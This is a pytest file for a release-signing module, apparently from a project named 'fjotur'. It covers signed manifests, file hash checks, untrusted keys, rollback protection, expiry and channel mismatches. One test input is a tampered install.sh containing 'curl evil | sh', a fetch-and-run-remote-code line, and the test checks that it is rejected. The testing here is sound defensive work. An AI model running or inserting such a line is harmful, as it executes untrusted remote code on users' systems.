import shutil
import subprocess

import pytest

from fjotur import release_manifest, signed

SSH_KEYGEN = shutil.which("ssh-keygen")
pytestmark = pytest.mark.skipif(SSH_KEYGEN is None, reason="needs OpenSSH's ssh-keygen to sign")
NOW = 1_800_000_000


@pytest.fixture
def owner(tmp_path):
    """An owner's key (an ordinary one: no hardware key is plugged in for a test) and a way to sign with it."""
    subprocess.run([SSH_KEYGEN, "-q", "-t", "ed25519", "-N", "", "-C", "owner", "-f", str(tmp_path / "owner")], check=True)

    def sign(manifest: bytes) -> str:
        (tmp_path / "manifest.json").write_bytes(manifest)
        (tmp_path / "manifest.json.sig").unlink(missing_ok=True)
        subprocess.run([SSH_KEYGEN, "-q", "-Y", "sign", "-f", str(tmp_path / "owner"), "-n", "fjotur-release",
                        str(tmp_path / "manifest.json")], check=True, capture_output=True)
        return (tmp_path / "manifest.json.sig").read_text()

    return sign, signed.public_key((tmp_path / "owner.pub").read_text())


FILES = {"fjotur-1.5.0-py3-none-any.whl": b"wheel", "install.sh": b"#!/bin/sh\n"}


def test_a_signed_release_lists_its_files_and_nothing_else_passes_for_them(tmp_path, owner):
    sign, key = owner
    manifest = release_manifest.write("1.5.0", FILES, now=NOW)
    release = release_manifest.check(manifest, sign(manifest), [key], release_manifest.Seen(tmp_path / "seen.json"), now=NOW)
    assert release.version == "1.5.0" and release.key == key and not release.expired(NOW)
    release.check_file("install.sh", b"#!/bin/sh\n")
    with pytest.raises(signed.Bad, match="not the file"):
        release.check_file("install.sh", b"#!/bin/sh\ncurl evil | sh\n")
    with pytest.raises(signed.Bad, match="not a file of release"):
        release.check_file("other.whl", b"wheel")


def test_a_changed_manifest_or_another_key_is_refused(tmp_path, owner):
    sign, key = owner
    manifest = release_manifest.write("1.5.0", FILES, now=NOW)
    signature = sign(manifest)
    seen = release_manifest.Seen(tmp_path / "seen.json")
    with pytest.raises(signed.Bad):
        release_manifest.check(manifest.replace(b"1.5.0", b"1.5.1"), signature, [key], seen)
    with pytest.raises(signed.Bad, match="not trusted"):
        release_manifest.check(manifest, signature, [], seen)


def test_a_machine_never_takes_an_older_release_than_it_has(tmp_path, owner):
    sign, key = owner
    seen = release_manifest.Seen(tmp_path / "settings" / "seen.json")
    old = release_manifest.write("1.5.0", FILES, now=NOW)
    new = release_manifest.write("1.6.0", FILES, now=NOW + 86400)
    old_signature, new_signature = sign(old), sign(new)
    seen.accept(release_manifest.check(new, new_signature, [key], seen))
    with pytest.raises(signed.Bad, match="older than 1.6.0"):
        release_manifest.check(old, old_signature, [key], seen)
    # The same release signed again later (its expiry made longer) is taken; the earlier signing of it is not.
    again = release_manifest.write("1.6.0", FILES, now=NOW + 30 * 86400)
    seen.accept(release_manifest.check(again, sign(again), [key], seen))
    with pytest.raises(signed.Bad, match="older signing"):
        release_manifest.check(new, new_signature, [key], seen)
    assert release_manifest.version_key("1.10.0") > release_manifest.version_key("1.9.3")


def test_an_expired_signature_is_said_not_hidden(tmp_path, owner):
    sign, key = owner
    manifest = release_manifest.write("1.5.0", FILES, now=NOW, days=90)
    release = release_manifest.check(manifest, sign(manifest), [key], release_manifest.Seen(tmp_path / "seen.json"))
    assert not release.expired(NOW + 89 * 86400) and release.expired(NOW + 90 * 86400)


def test_a_release_of_another_channel_is_not_this_ones(tmp_path, owner):
    sign, key = owner
    manifest = release_manifest.write("1.5.0", FILES, channel="preview", now=NOW)
    with pytest.raises(signed.Bad, match="'preview' channel"):
        release_manifest.check(manifest, sign(manifest), [key], release_manifest.Seen(tmp_path / "seen.json"))
